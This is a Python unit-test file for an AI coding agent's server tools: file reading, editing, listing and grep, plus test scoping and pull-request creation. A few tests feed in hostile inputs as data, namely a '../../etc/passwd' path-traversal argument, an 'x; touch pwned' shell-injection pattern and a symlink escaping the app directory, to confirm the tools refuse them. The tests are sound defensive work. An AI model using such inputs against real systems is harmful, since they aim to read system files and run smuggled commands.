"""Unit tests for dev_agent_server.py's pure logic — payload validation, the
tool implementations that don't need a real cloned working tree end-to-end,
and the trace-scanning helpers run_job relies on. No Docker, no live
Anthropic key, no real git/GitHub calls: subprocess and network boundaries
are mocked. Run with: python3 -m unittest test_dev_agent_server -v

Deliberately NOT covering _run_coding_loop or run_job end-to-end here — that
needs a real (or thoroughly mocked) Anthropic client and checked-out working
tree, which is what run_local_sandbox.sh's live Docker run is for.
"""

from __future__ import annotations

import json
import os
import shutil
import tempfile
import time
import unittest
import urllib.parse
from unittest.mock import patch

import dev_agent_server as srv


def _valid_payload(**overrides):
    payload = {
        "correlation_id": "corr-1",
        "target_app": "processa",
        "git_branch": "staging",
        "work_item_description": "Fix the thing.",
        "agent_config": {"system_prompt": "You are helpful.", "model": "claude-haiku-4-5", "api_key": "sk-test"},
        "tools": [
            {"name": "read_file", "description": "Read a file.", "input_schema": {"type": "object", "properties": {}}},
        ],
        "github_token": "gh-test-token",
        "callback_url": "https://processa.example.com/api/method/processa.api.agent_callback.report_result",
    }
    payload.update(overrides)
    return payload


class TestValidatePayloadTools(unittest.TestCase):
    def test_valid_payload_passes(self):
        self.assertIsNone(srv._validate_payload(_valid_payload()))

    def test_missing_tools_field_rejected(self):
        payload = _valid_payload()
        del payload["tools"]
        self.assertIn("Missing required field", srv._validate_payload(payload))

    def test_empty_tools_list_rejected(self):
        error = srv._validate_payload(_valid_payload(tools=[]))
        self.assertIn("non-empty list", error)

    def test_tools_not_a_list_rejected(self):
        error = srv._validate_payload(_valid_payload(tools={"name": "read_file"}))
        self.assertIn("non-empty list", error)

    def test_tool_missing_required_field_rejected(self):
        error = srv._validate_payload(_valid_payload(tools=[{"name": "read_file"}]))
        self.assertIn("missing required field", error)
        self.assertIn("description", error)

    def test_unknown_tool_name_rejected(self):
        error = srv._validate_payload(_valid_payload(tools=[
            {"name": "delete_everything", "description": "x", "input_schema": {}},
        ]))
        self.assertIn("delete_everything", error)
        self.assertIn("no implementation", error)

    def test_all_known_tool_names_accepted(self):
        tools = [
            {"name": name, "description": "x", "input_schema": {"type": "object", "properties": {}}}
            for name in sorted(srv._KNOWN_TOOL_NAMES)
        ]
        self.assertIsNone(srv._validate_payload(_valid_payload(tools=tools)))


class TestReadFile(unittest.TestCase):
    def setUp(self):
        self.app_dir = os.path.realpath(tempfile.mkdtemp())
        self._write("f.py", "".join(f"line{i}\n" for i in range(1, 11)))  # 10 lines

    def tearDown(self):
        shutil.rmtree(self.app_dir, ignore_errors=True)

    def _write(self, rel_path, content):
        with open(os.path.join(self.app_dir, rel_path), "w", encoding="utf-8") as fh:
            fh.write(content)

    def test_no_offset_or_limit_returns_the_whole_file(self):
        result = srv._tool_read_file(self.app_dir, {"path": "f.py"})
        self.assertEqual(result["content"], "".join(f"line{i}\n" for i in range(1, 11)))
        self.assertNotIn("total_lines", result)

    def test_offset_and_limit_return_a_1_indexed_inclusive_slice(self):
        result = srv._tool_read_file(self.app_dir, {"path": "f.py", "offset": 3, "limit": 2})
        self.assertEqual(result["content"], "line3\nline4\n")
        self.assertEqual(result["total_lines"], 10)
        self.assertEqual(result["returned_lines"], "3-4")

    def test_offset_alone_reads_to_end_of_file(self):
        result = srv._tool_read_file(self.app_dir, {"path": "f.py", "offset": 9})
        self.assertEqual(result["content"], "line9\nline10\n")

    def test_missing_file_is_still_reported_as_not_found(self):
        result = srv._tool_read_file(self.app_dir, {"path": "nope.py", "offset": 1})
        self.assertEqual(result, {"found": False, "content": ""})


class TestEditFile(unittest.TestCase):
    def setUp(self):
        # realpath: on macOS, mkdtemp() returns a path through a symlink
        # (/var/folders/... -> /private/var/folders/...), and _safe_path
        # itself realpath()s before its prefix check — without matching that
        # here too, the two sides disagree and every call looks like an
        # escape attempt. BENCH_DIR in real use is never symlinked, so this
        # is purely a test-fixture concern, not something _safe_path itself
        # needs to guard against differently.
        self.app_dir = os.path.realpath(tempfile.mkdtemp())

    def tearDown(self):
        shutil.rmtree(self.app_dir, ignore_errors=True)

    def _write(self, rel_path, content):
        abs_path = os.path.join(self.app_dir, rel_path)
        os.makedirs(os.path.dirname(abs_path) or self.app_dir, exist_ok=True)
        with open(abs_path, "w", encoding="utf-8") as fh:
            fh.write(content)

    def _read(self, rel_path):
        with open(os.path.join(self.app_dir, rel_path), encoding="utf-8") as fh:
            return fh.read()

    def test_replaces_a_unique_match(self):
        self._write("foo.py", "def foo():\n    return 1\n")
        result = srv._tool_edit_file(self.app_dir, {
            "path": "foo.py", "old_string": "return 1", "new_string": "return 2",
        })
        self.assertEqual(result, {"edited": True, "path": "foo.py"})
        self.assertEqual(self._read("foo.py"), "def foo():\n    return 2\n")

    def test_zero_matches_is_an_error_not_a_silent_noop(self):
        self._write("foo.py", "def foo():\n    return 1\n")
        result = srv._tool_edit_file(self.app_dir, {
            "path": "foo.py", "old_string": "return 999", "new_string": "return 2",
        })
        self.assertIn("error", result)
        self.assertEqual(self._read("foo.py"), "def foo():\n    return 1\n")  # untouched

    def test_a_miss_returns_the_current_text_around_the_closest_line(self):
        self._write("foo.py", "import os\n\n\ndef foo():\n    return 1\n\n\nx = 2\n")
        result = srv._tool_edit_file(self.app_dir, {
            "path": "foo.py", "old_string": "def foo():\n    return 3\n", "new_string": "def foo():\n    return 4\n",
        })
        self.assertIn("error", result)
        self.assertEqual(result["current_lines"], "1-8")
        self.assertIn("    return 1\n", result["current_text"])

    def test_a_miss_with_nothing_close_returns_only_the_error(self):
        self._write("foo.py", "def foo():\n    return 1\n")
        result = srv._tool_edit_file(self.app_dir, {
            "path": "foo.py", "old_string": "class Unrelated(Base):", "new_string": "x",
        })
        self.assertIn("error", result)
        self.assertNotIn("current_text", result)

    def test_ambiguous_match_is_rejected(self):
        self._write("foo.py", "x = 1\nx = 1\n")
        result = srv._tool_edit_file(self.app_dir, {
            "path": "foo.py", "old_string": "x = 1", "new_string": "x = 2",
        })
        self.assertIn("error", result)
        self.assertIn("2 times", result["error"])
        self.assertEqual(self._read("foo.py"), "x = 1\nx = 1\n")  # untouched

    def test_missing_file_is_an_error(self):
        result = srv._tool_edit_file(self.app_dir, {
            "path": "nope.py", "old_string": "a", "new_string": "b",
        })
        self.assertIn("error", result)

    def test_path_escape_is_rejected(self):
        result = srv._tool_edit_file(self.app_dir, {
            "path": "../../etc/passwd", "old_string": "a", "new_string": "b",
        })
        self.assertIn("error", result)


class TestListFiles(unittest.TestCase):
    """Confirmed live (2026-09-06): a 500-file cap silently truncated a real
    listing (processa alone has 738 files), and the model never acted on the
    truncated flag it was given — it just kept guessing narrower
    path_prefix values for a file that (separately) turned out not to
    exist, and burned its whole turn budget without ever finishing. The cap
    itself is still real (a pathological repo must not return an unbounded
    response) — these tests fix the boundary at a small, testable size."""

    def setUp(self):
        self.app_dir = os.path.realpath(tempfile.mkdtemp())

    def tearDown(self):
        shutil.rmtree(self.app_dir, ignore_errors=True)

    def _make_files(self, count):
        for i in range(count):
            path = os.path.join(self.app_dir, f"file_{i:04d}.txt")
            with open(path, "w", encoding="utf-8") as fh:
                fh.write("x")

    def test_under_the_cap_is_not_truncated(self):
        self._make_files(5)
        with patch.object(srv, "_LIST_FILES_MAX", 10):
            result = srv._tool_list_files(self.app_dir, {})
        self.assertEqual(result["count"], 5)
        self.assertFalse(result["truncated"])
        self.assertEqual(len(result["files"]), 5)

    def test_over_the_cap_is_truncated_at_exactly_the_cap(self):
        self._make_files(15)
        with patch.object(srv, "_LIST_FILES_MAX", 10):
            result = srv._tool_list_files(self.app_dir, {})
        self.assertEqual(result["count"], 10)
        self.assertTrue(result["truncated"])
        self.assertEqual(len(result["files"]), 10)

    def test_default_cap_covers_a_realistic_target_app(self):
        """The real processa app alone has 738 files under its own tree
        (confirmed live) — the default cap must clear that with headroom,
        not just the boundary this test asserts."""
        self.assertGreater(srv._LIST_FILES_MAX, 738)

    def test_a_size_cap_truncates_before_the_count_cap_does(self):
        """Confirmed live (2026-09-07): an unscoped call on a real app returned
        a ~277KB listing well under the 5000-file count cap — one call alone
        accounted for the bulk of a run's token usage, resent on every later
        turn. Long paths must trip a size limit before the count ever does."""
        self._make_files(50)  # ~14 chars each ≈ 700 chars total — count cap (10) won't fire
        with patch.object(srv, "_LIST_FILES_MAX", 1000), patch.object(srv, "_LIST_FILES_MAX_CHARS", 100):
            result = srv._tool_list_files(self.app_dir, {})
        self.assertTrue(result["truncated"])
        self.assertLess(result["count"], 50)

    def test_under_both_caps_is_not_truncated(self):
        self._make_files(5)
        with patch.object(srv, "_LIST_FILES_MAX", 1000), patch.object(srv, "_LIST_FILES_MAX_CHARS", 100_000):
            result = srv._tool_list_files(self.app_dir, {})
        self.assertFalse(result["truncated"])
        self.assertEqual(result["count"], 5)

    def test_default_size_cap_is_well_under_the_277kb_seen_live(self):
        self.assertLess(srv._LIST_FILES_MAX_CHARS, 277_000)

    def test_every_file_under_the_asked_prefix_comes_with_its_line_count(self):
        os.makedirs(os.path.join(self.app_dir, "src"))
        with open(os.path.join(self.app_dir, "src", "three.py"), "w", encoding="utf-8") as fh:
            fh.write("a\nb\nc")
        with open(os.path.join(self.app_dir, "src", "ends_in_newline.js"), "w", encoding="utf-8") as fh:
            fh.write("a\nb\n")
        result = srv._tool_list_files(self.app_dir, {"path_prefix": "src"})
        self.assertEqual(result["line_counts"], {"src/three.py": 3, "src/ends_in_newline.js": 3})
        self.assertEqual(sorted(result["files"]), sorted(result["line_counts"]))

    def test_an_unscoped_listing_counts_no_lines(self):
        with open(os.path.join(self.app_dir, "three.py"), "w", encoding="utf-8") as fh:
            fh.write("a\nb\nc")
        result = srv._tool_list_files(self.app_dir, {})
        self.assertEqual(result["files"], ["three.py"])
        self.assertEqual(result["line_counts"], {})

    def test_dependency_and_build_directories_are_not_walked(self):
        for skipped in ("node_modules", "dist", "__pycache__"):
            os.makedirs(os.path.join(self.app_dir, skipped))
            open(os.path.join(self.app_dir, skipped, "x.js"), "w").close()
        open(os.path.join(self.app_dir, "keep.py"), "w").close()
        self.assertEqual(srv._tool_list_files(self.app_dir, {})["files"], ["keep.py"])

    def test_a_binary_or_broken_file_has_no_line_count(self):
        with open(os.path.join(self.app_dir, "logo.png"), "wb") as fh:
            fh.write(b"\x89PNG\0\0\n")
        os.symlink(os.path.join(self.app_dir, "missing"), os.path.join(self.app_dir, "broken"))
        result = srv._tool_list_files(self.app_dir, {"path_prefix": "."})
        self.assertEqual(result["line_counts"], {"logo.png": None, "broken": None})

    def test_a_symlink_out_of_the_app_is_not_opened(self):
        outside = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
        outside.write("secret\nsecret\n")
        outside.close()
        self.addCleanup(os.unlink, outside.name)
        os.symlink(outside.name, os.path.join(self.app_dir, "escape.txt"))
        with patch("builtins.open", wraps=open) as opened:
            result = srv._tool_list_files(self.app_dir, {"path_prefix": "."})
        self.assertIsNone(result["line_counts"]["escape.txt"])
        self.assertNotIn(os.path.realpath(outside.name), [os.path.realpath(c.args[0]) for c in opened.call_args_list])


class TestDispatchToolRouting(unittest.TestCase):
    def setUp(self):
        self.app_dir = tempfile.mkdtemp()
        self.run_ctx = {
            "git_branch": "staging", "work_item_description": "Fix it.",
            "github_token": "gh-token", "correlation_id": "corr-1",
        }

    def tearDown(self):
        shutil.rmtree(self.app_dir, ignore_errors=True)

    def test_unknown_tool_name_returns_a_structured_error_not_a_crash(self):
        result = srv._dispatch_tool(self.app_dir, "processa", "not_a_real_tool", {}, self.run_ctx)
        self.assertIn("error", result)
        self.assertIn("not_a_real_tool", result["error"])

    def test_open_pull_request_routes_to_the_new_handler(self):
        with patch.object(srv, "_tool_open_pull_request", return_value={"pr_url": "https://x"}) as mock_fn:
            result = srv._dispatch_tool(self.app_dir, "processa", "open_pull_request", {"summary": "did stuff"}, self.run_ctx)
        mock_fn.assert_called_once_with("processa", {"summary": "did stuff"}, self.run_ctx)
        self.assertEqual(result, {"pr_url": "https://x"})

    def test_edit_file_routes_to_the_new_handler(self):
        with patch.object(srv, "_tool_edit_file", return_value={"edited": True}) as mock_fn:
            args = {"path": "a.py", "old_string": "x", "new_string": "y"}
            result = srv._dispatch_tool(self.app_dir, "processa", "edit_file", args, self.run_ctx)
        mock_fn.assert_called_once_with(self.app_dir, args)
        self.assertEqual(result, {"edited": True})


class TestOpenPullRequestTool(unittest.TestCase):
    def setUp(self):
        self.run_ctx = {
            "git_branch": "staging", "work_item_description": "Fix it.",
            "github_token": "gh-token", "correlation_id": "corr-1",
        }

    def test_no_changes_is_an_error_before_anything_else_runs(self):
        with patch.object(srv, "_collect_changed_files", return_value={}), patch.object(
            srv, "_tests_for_tree"
        ) as mock_run_tests, patch.object(srv, "_open_pr") as mock_open_pr:
            result = srv._tool_open_pull_request("processa", {"summary": "nothing"}, self.run_ctx)
        self.assertIn("error", result)
        mock_run_tests.assert_not_called()
        mock_open_pr.assert_not_called()

    def test_takes_the_test_result_for_the_tree_as_it_stands(self):
        with patch.object(srv, "_collect_changed_files", return_value={"a.py": "content"}), patch.object(
            srv, "_tests_for_tree", return_value=(True, "out", "err", [])
        ) as mock_run_tests, patch.object(
            srv, "_open_pr", return_value=("https://github.com/x/y/pull/1", None)
        ) as mock_open_pr:
            result = srv._tool_open_pull_request("processa", {"summary": "did stuff"}, self.run_ctx)
        mock_run_tests.assert_called_once_with("processa", "staging")
        self.assertEqual(
            result,
            {"pr_url": "https://github.com/x/y/pull/1", "tests_passed": True, "test_outcome": "passed", "failing_tests": []},
        )
        args, kwargs = mock_open_pr.call_args
        self.assertEqual(args[0], "processa")
        self.assertEqual(args[1], "staging")
        self.assertIs(kwargs["tests_passed"], True)
        self.assertEqual(kwargs["stderr_tail"], "err")

    def test_a_pr_with_no_test_run_reports_tests_not_run_not_passed(self):
        with patch.object(srv, "_collect_changed_files", return_value={"a.py": "content"}), patch.object(
            srv, "_tests_for_tree", return_value=(None, "No test file matches the changed files, so no tests ran.", "", [])
        ), patch.object(srv, "_open_pr", return_value=("https://github.com/x/y/pull/1", None)):
            result = srv._tool_open_pull_request("processa", {"summary": "did stuff"}, self.run_ctx)
        self.assertEqual((result["tests_passed"], result["test_outcome"]), (None, "not_run"))
        self.assertEqual(srv._tests_status(result["tests_passed"]), "tests_not_run")

    def test_pr_error_surfaces_with_test_status_attached(self):
        with patch.object(srv, "_collect_changed_files", return_value={"a.py": "content"}), patch.object(
            srv, "_tests_for_tree", return_value=(False, "out", "boom", ["test_thing (module.TestCase)"])
        ), patch.object(srv, "_open_pr", return_value=(None, "GitHub API error (500)")):
            result = srv._tool_open_pull_request("processa", {"summary": "did stuff"}, self.run_ctx)
        self.assertEqual(
            result,
            {
                "error": "GitHub API error (500)", "tests_passed": False, "test_outcome": "failed",
                "failing_tests": ["test_thing (module.TestCase)"],
            },
        )


class TestTheCommitIsReported(unittest.TestCase):
    def test_the_head_commit_comes_from_git_in_the_app_directory(self):
        done = srv.subprocess.CompletedProcess("c", 0, "abc123\n", "")
        with patch.object(srv, "_run", return_value=done) as run:
            self.assertEqual(srv._head_commit("processa"), "abc123")
        self.assertIn("git rev-parse HEAD", run.call_args.args[0])
        self.assertIn("apps/processa", run.call_args.args[0])


class TestScopedTests(unittest.TestCase):
    def setUp(self):
        self.app_dir = os.path.realpath(tempfile.mkdtemp())
        for rel in (
            "processa/api/agent_callback.py", "processa/tests/test_agent_callback.py",
            "processa/processa/doctype/x/x.py", "processa/processa/doctype/x/x.json",
            "processa/processa/doctype/x/test_x.py", "processa/utils.py",
        ):
            path = os.path.join(self.app_dir, rel)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            open(path, "w").close()

    def tearDown(self):
        shutil.rmtree(self.app_dir, ignore_errors=True)

    def test_a_changed_source_file_maps_to_the_test_file_of_its_name(self):
        modules = srv._test_modules_for(self.app_dir, ["processa/api/agent_callback.py"])
        self.assertEqual(modules, ["processa.tests.test_agent_callback"])

    def test_a_changed_test_file_is_its_own_target(self):
        modules = srv._test_modules_for(self.app_dir, ["processa/tests/test_agent_callback.py"])
        self.assertEqual(modules, ["processa.tests.test_agent_callback"])

    def test_a_doctype_json_and_controller_map_to_one_test_module(self):
        paths = ["processa/processa/doctype/x/x.json", "processa/processa/doctype/x/x.py"]
        self.assertEqual(srv._test_modules_for(self.app_dir, paths), ["processa.processa.doctype.x.test_x"])

    def test_a_file_with_no_test_and_other_file_types_map_to_nothing(self):
        paths = ["processa/utils.py", "README.md", "processa/public/a.js"]
        self.assertEqual(srv._test_modules_for(self.app_dir, paths), [])

    def test_no_matching_test_runs_nothing_and_says_so(self):
        with patch.object(srv, "_changed_paths", return_value=["processa/utils.py"]), patch.object(
            srv, "_test_modules_for", return_value=[]
        ), patch.object(srv, "_run") as run:
            passed, stdout, _stderr, failing = srv._run_tests("processa", "staging")
        run.assert_not_called()
        self.assertIsNone(passed)
        self.assertIn("no tests ran", stdout)
        self.assertEqual(failing, [])

    def test_each_target_runs_on_its_own_and_one_failure_fails_the_run(self):
        ok = srv.subprocess.CompletedProcess("c", 0, "fine\n", "")
        bad = srv.subprocess.CompletedProcess("c", 1, "FAIL: test_b (m.B)\n", "")
        with patch.object(srv, "_changed_paths", return_value=["a"]), patch.object(
            srv, "_test_modules_for", return_value=["m.a", "m.b"]
        ), patch.object(srv, "_run", side_effect=[ok, bad]) as run:
            passed, out, _err, failing = srv._run_tests("processa", "staging")
        self.assertTrue(out.startswith("Test modules run: m.a"))
        self.assertEqual(run.call_count, 2)
        self.assertIn("--module m.a", run.call_args_list[0].args[0])
        self.assertFalse(passed)
        self.assertEqual(failing, ["test_b (m.B)"])

    def test_the_site_is_migrated_only_for_schema_paths(self):
        self.assertTrue(srv._needs_migrate(["processa/processa/doctype/x/x.json"]))
        self.assertTrue(srv._needs_migrate(["processa/patches/v1/p.py"]))
        self.assertTrue(srv._needs_migrate(["processa/patches.txt"]))
        self.assertTrue(srv._needs_migrate(["processa/fixtures/x.json"]))
        self.assertFalse(srv._needs_migrate(["processa/api/x.py", "processa/public/a.js"]))
        self.assertFalse(srv._needs_migrate([]))


class TestTestsRunOncePerTree(unittest.TestCase):
    def setUp(self):
        srv._test_results.clear()

    def test_an_unchanged_tree_reuses_the_last_result(self):
        with patch.object(srv, "_tree_fingerprint", return_value="sha:1"), patch.object(
            srv, "_run_tests", return_value=(True, "o", "e", [])
        ) as run:
            first = srv._tests_for_tree("processa", "staging")
            second = srv._tests_for_tree("processa", "staging")
        run.assert_called_once()
        self.assertEqual(first, second)

    def test_a_changed_tree_runs_the_tests_again(self):
        with patch.object(srv, "_tree_fingerprint", side_effect=["sha:1", "sha:2"]), patch.object(
            srv, "_run_tests", return_value=(True, "o", "e", [])
        ) as run:
            srv._tests_for_tree("processa", "staging")
            srv._tests_for_tree("processa", "staging")
        self.assertEqual(run.call_count, 2)

    def test_a_failing_result_is_reused_too(self):
        with patch.object(srv, "_tree_fingerprint", return_value="sha:1"), patch.object(
            srv, "_run_tests", return_value=(False, "o", "e", ["t"])
        ) as run:
            srv._tests_for_tree("processa", "staging")
            again = srv._tests_for_tree("processa", "staging")
        run.assert_called_once()
        self.assertFalse(again[0])


class TestCompositeTools(unittest.TestCase):
    def setUp(self):
        self.app_dir = os.path.realpath(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.app_dir, ignore_errors=True)

    def _write(self, rel, content):
        path = os.path.join(self.app_dir, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(content)

    def _git_repo(self):
        for cmd in ("git init -q", "git add -A", "git -c user.email=a@b -c user.name=t commit -q -m x"):
            subprocess_run = srv.subprocess.run(cmd, shell=True, cwd=self.app_dir, capture_output=True)
            self.assertEqual(subprocess_run.returncode, 0, subprocess_run.stderr)

    def test_read_files_returns_every_file_in_order(self):
        self._write("a.py", "one")
        self._write("b/c.py", "two")
        result = srv._tool_read_files(self.app_dir, {"paths": ["a.py", "b/c.py", "missing.py"]})
        self.assertEqual([f["path"] for f in result["files"]], ["a.py", "b/c.py", "missing.py"])
        self.assertEqual(result["files"][0]["content"], "one")
        self.assertFalse(result["files"][2]["found"])

    def test_read_files_cuts_a_long_file_and_says_so(self):
        self._write("big.py", "x" * (srv._READ_FILES_MAX_CHARS + 5))
        big = srv._tool_read_files(self.app_dir, {"paths": ["big.py"]})["files"][0]
        self.assertEqual(len(big["content"]), srv._READ_FILES_MAX_CHARS)
        self.assertTrue(big["truncated"])

    def test_read_files_refuses_a_bad_list_and_a_path_outside_the_app(self):
        self.assertIn("error", srv._tool_read_files(self.app_dir, {"paths": []}))
        self.assertIn("error", srv._tool_read_files(self.app_dir, {"paths": ["a"] * (srv._READ_FILES_MAX + 1)}))
        escaped = srv._tool_read_files(self.app_dir, {"paths": ["../outside"]})["files"][0]
        self.assertIn("escapes", escaped["error"])

    def test_grep_files_finds_lines_in_tracked_and_new_files(self):
        self._write("a.py", "alpha\nneedle here\n")
        self._git_repo()
        self._write("new.py", "another needle\n")
        result = srv._tool_grep_files(self.app_dir, {"pattern": "needle", "literal": True})
        self.assertEqual(
            sorted((m["path"], m["line"]) for m in result["matches"]), [("a.py", 2), ("new.py", 1)],
        )
        self.assertFalse(result["truncated"])

    def test_grep_files_is_limited_to_the_prefix(self):
        self._write("src/a.py", "needle\n")
        self._write("other/b.py", "needle\n")
        self._git_repo()
        result = srv._tool_grep_files(self.app_dir, {"pattern": "needle", "path_prefix": "src"})
        self.assertEqual([m["path"] for m in result["matches"]], ["src/a.py"])

    def test_grep_files_caps_the_matches_and_the_line_width(self):
        self._write("a.py", ("needle " + "y" * 400 + "\n") * (srv._GREP_MAX_MATCHES + 5))
        self._git_repo()
        result = srv._tool_grep_files(self.app_dir, {"pattern": "needle"})
        self.assertEqual(result["count"], srv._GREP_MAX_MATCHES)
        self.assertTrue(result["truncated"])
        self.assertEqual(len(result["matches"][0]["text"]), srv._GREP_LINE_CHARS)

    def test_grep_files_treats_the_pattern_as_data_not_shell(self):
        self._write("a.py", "x\n")
        self._git_repo()
        result = srv._tool_grep_files(self.app_dir, {"pattern": "x; touch pwned"})
        self.assertEqual(result["matches"], [])
        self.assertFalse(os.path.exists(os.path.join(self.app_dir, "pwned")))

    def test_grep_files_reports_a_pattern_git_cannot_parse(self):
        self._write("a.py", "x\n")
        self._git_repo()
        self.assertIn("error", srv._tool_grep_files(self.app_dir, {"pattern": "("}))

    def test_grep_files_refuses_an_empty_pattern_and_an_outside_prefix(self):
        self.assertIn("error", srv._tool_grep_files(self.app_dir, {"pattern": "  "}))
        self.assertIn("escapes", srv._tool_grep_files(self.app_dir, {"pattern": "a", "path_prefix": "../x"})["error"])

    def test_apply_edits_applies_all_in_order(self):
        self._write("a.py", "one two")
        self._write("b.py", "three")
        result = srv._tool_apply_edits(self.app_dir, {"edits": [
            {"path": "a.py", "old_string": "one", "new_string": "1"},
            {"path": "a.py", "old_string": "two", "new_string": "2"},
            {"path": "b.py", "old_string": "three", "new_string": "3"},
        ]})
        self.assertEqual(result, {"edited": True, "applied": 3, "paths": ["a.py", "b.py"]})
        with open(os.path.join(self.app_dir, "a.py")) as fh:
            self.assertEqual(fh.read(), "1 2")

    def test_apply_edits_stops_at_the_first_failure_and_keeps_the_earlier_ones(self):
        self._write("a.py", "one")
        result = srv._tool_apply_edits(self.app_dir, {"edits": [
            {"path": "a.py", "old_string": "one", "new_string": "1"},
            {"path": "a.py", "old_string": "absent", "new_string": "x"},
            {"path": "a.py", "old_string": "1", "new_string": "never"},
        ]})
        self.assertFalse(result["edited"])
        self.assertEqual((result["applied"], result["failed_edit"], result["paths"]), (1, 1, ["a.py"]))
        with open(os.path.join(self.app_dir, "a.py")) as fh:
            self.assertEqual(fh.read(), "1")

    def test_apply_edits_refuses_a_bad_list(self):
        self.assertIn("error", srv._tool_apply_edits(self.app_dir, {"edits": []}))
        self.assertIn("error", srv._tool_apply_edits(self.app_dir, {"edits": ["nope"]}))
        too_many = [{"path": "a", "old_string": "a", "new_string": "b"}] * (srv._APPLY_EDITS_MAX + 1)
        self.assertIn("error", srv._tool_apply_edits(self.app_dir, {"edits": too_many}))


class TestCompositeActionsOverHttp(unittest.TestCase):
    def setUp(self):
        self.bench_dir = os.path.realpath(tempfile.mkdtemp())
        self.app_dir = os.path.join(self.bench_dir, "apps", "processa")
        os.makedirs(self.app_dir)
        self.addCleanup(shutil.rmtree, self.bench_dir, ignore_errors=True)
        patcher = patch.object(srv, "BENCH_DIR", self.bench_dir)
        patcher.start()
        self.addCleanup(patcher.stop)

    def _payload(self, action, args):
        return {
            "action": action, "target_app": "processa", "git_branch": "staging",
            "work_item_description": "Fix the thing.", "args": args, "github_token": "gh-token",
        }

    def test_the_three_actions_are_valid_for_tool_call(self):
        for action in ("read_files", "grep_files", "apply_edits"):
            self.assertIsNone(srv._validate_tool_call_payload(self._payload(action, {})), action)

    def test_apply_edits_commits_every_changed_path_once(self):
        for name, text in (("a.py", "one"), ("b.py", "two")):
            with open(os.path.join(self.app_dir, name), "w") as fh:
                fh.write(text)
        edits = [
            {"path": "a.py", "old_string": "one", "new_string": "1"},
            {"path": "b.py", "old_string": "two", "new_string": "2"},
        ]
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(True, None)
        ) as commit:
            result = srv._handle_tool_call(self._payload("apply_edits", {"edits": edits}))
        self.assertTrue(result["edited"])
        commit.assert_called_once()
        self.assertEqual(commit.call_args.args[2], ["a.py", "b.py"])

    def test_a_failed_first_edit_commits_nothing(self):
        edits = [{"path": "missing.py", "old_string": "a", "new_string": "b"}]
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push"
        ) as commit:
            result = srv._handle_tool_call(self._payload("apply_edits", {"edits": edits}))
        self.assertFalse(result["edited"])
        commit.assert_not_called()


class TestDeletedFilesReachThePr(unittest.TestCase):
    """A file removed with delete_file used to be dropped from the changed files, so a delete-only change opened no PR."""

    def _repo_with_deleted_file(self):
        bench = os.path.realpath(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, bench, True)
        app_dir = os.path.join(bench, "apps", "processa")
        os.makedirs(app_dir)

        def run(cmd):
            return srv._run(f"cd {app_dir} && {cmd}")

        run("git init -q -b staging && git -c user.email=t@t -c user.name=t commit -q --allow-empty -m init")
        with open(os.path.join(app_dir, "old.vue"), "w") as fh:
            fh.write("x")
        run("git add old.vue && git -c user.email=t@t -c user.name=t commit -q -m add && git checkout -q -b work")
        # Like the mobile clone in the image: the base exists only as a remote-tracking ref, not as a local branch.
        run("git update-ref refs/remotes/origin/staging staging && git branch -q -D staging")
        srv._tool_delete_file(app_dir, {"path": "old.vue"})
        run("git add -- old.vue && git -c user.email=t@t -c user.name=t commit -q -m delete")
        return bench

    def test_a_committed_deletion_is_a_changed_file(self):
        bench = self._repo_with_deleted_file()
        with patch.object(srv, "BENCH_DIR", bench):
            self.assertEqual(srv._collect_changed_files("processa", "staging"), {"old.vue": None})

    def test_a_delete_only_change_opens_a_pr(self):
        bench = self._repo_with_deleted_file()
        run_ctx = {"git_branch": "staging", "work_item_description": "Remove old.vue.", "github_token": "t", "correlation_id": "c"}
        with patch.object(srv, "BENCH_DIR", bench), patch.object(
            srv, "_run_tests", return_value=(True, "", "", [])
        ), patch.object(srv, "_open_pr", return_value=("https://github.com/x/y/pull/2", None)) as mock_open_pr:
            result = srv._tool_open_pull_request("processa", {"summary": "removed"}, run_ctx)
        self.assertEqual(result["pr_url"], "https://github.com/x/y/pull/2")
        self.assertEqual(mock_open_pr.call_args[0][3], {"old.vue": None})

    def test_open_pr_deletes_the_file_on_the_pr_branch(self):
        calls = []

        def fake_github(method, url, token, ok=(200, 201), json_body=None):
            calls.append((method, url, json_body))
            if method == "GET" and "/git/ref/" in url:
                return {"object": {"sha": "base"}}
            if method == "GET" and "/contents/old.vue" in url:
                return {"sha": "abc"}
            if method == "POST" and url.endswith("/pulls"):
                return {"html_url": "https://github.com/x/y/pull/3", "number": 3}
            return {}

        with patch.object(srv, "_repo_for_local_clone", return_value="x/y"), patch.object(
            srv, "_github_request", side_effect=fake_github
        ), patch.object(srv, "_pending_paths", return_value={"old.vue"}):
            pr_url, err = srv._open_pr("processa", "staging", "Remove old.vue.", {"old.vue": None}, "t", "c", "removed")
        self.assertEqual((pr_url, err), ("https://github.com/x/y/pull/3", None))
        deletes = [c for c in calls if c[0] == "DELETE"]
        self.assertEqual(len(deletes), 1)
        self.assertTrue(deletes[0][1].endswith("/contents/old.vue"))
        self.assertEqual(deletes[0][2]["sha"], "abc")
        self.assertFalse([c for c in calls if c[0] == "PUT" and "/contents/" in c[1]])
        pr_body = next(c[2]["body"] for c in calls if c[0] == "POST" and c[1].endswith("/pulls"))
        self.assertIn("`old.vue` (deleted)", pr_body)


class TestAPushedChangeIsNotCommittedAgain(unittest.TestCase):
    """Files the fast tools or a session checkpoint pushed are already on the branch, so only the pull request is created."""

    def _open(self, files, pending):
        calls = []

        def fake(method, url, token, ok=(200, 201), json_body=None):
            calls.append((method, url))
            if method == "POST" and url.endswith("/pulls"):
                return {"html_url": "https://github.com/x/y/pull/7", "number": 7}
            return {"object": {"sha": "base"}, "sha": "abc"}

        with patch.object(srv, "_repo_for_local_clone", return_value="x/y"), patch.object(
            srv, "_github_request", side_effect=fake
        ), patch.object(srv, "_pending_paths", return_value=pending):
            result = srv._open_pr("processa", "staging", "Fix.", files, "t", "c", "done", work_item_id="WI-1")
        return result, calls

    def test_a_fully_pushed_change_makes_no_branch_or_file_calls(self):
        result, calls = self._open({"a.py": "x", "b.py": None}, pending=set())
        self.assertEqual(result, ("https://github.com/x/y/pull/7", None))
